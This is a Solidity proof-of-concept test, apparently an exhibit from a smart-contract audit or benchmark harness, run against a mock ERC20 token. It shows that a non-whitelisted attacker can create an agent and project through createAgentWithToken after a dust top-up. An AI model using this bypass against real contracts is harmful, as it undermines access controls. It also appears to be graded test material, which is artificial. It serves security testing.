// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_201_L14_r1 is ExhibitHarness {
    address internal constant ATTACKER = address(0xBEEF);
    uint256 internal constant COST = 100e18;
    uint256 internal constant DUST = 1e18;

    function _configurePayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), COST);
    }

    function _fundAttacker() private {
        mockToken.mint(ATTACKER, 1000e18);
        vm.prank(ATTACKER);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);

        _configurePayment();
        _fundAttacker();

        // Attacker is NOT whitelisted.
        assertFalse(blueprint.isWhitelistUser(ATTACKER), "attacker unexpectedly whitelisted");

        // Step 1: attacker tops up a dust amount via userTopUp.
        vm.prank(ATTACKER);
        blueprint.userTopUp(address(mockToken), DUST);
        assertEq(blueprint.userTopUpMp(ATTACKER, address(mockToken)), DUST, "topup not recorded");

        uint256 balBefore = mockToken.balanceOf(ATTACKER);

        // Step 2: attacker creates an agent with token payment (separate tx).
        string memory proposal = "eyJ0eXBlIjoiREEifQ==";
        string memory serverURL = "https://example.com";
        vm.prank(ATTACKER);
        bytes32 requestID = blueprint.createAgentWithToken(
            projectId, proposal, address(0), serverURL, address(mockToken)
        );

        // Harmful outcome: non-whitelisted attacker created an agent/project.
        assertTrue(requestID != bytes32(0), "agent not created");
        assertEq(blueprint.getLatestUserProjectID(ATTACKER), projectId, "project not attributed to attacker");
        assertFalse(blueprint.isWhitelistUser(ATTACKER), "attacker became whitelisted");

        // Payment was pulled from wallet in full; dust top-up did not offset the cost.
        assertEq(balBefore - mockToken.balanceOf(ATTACKER), COST, "cost not fully charged from wallet");
    }
}
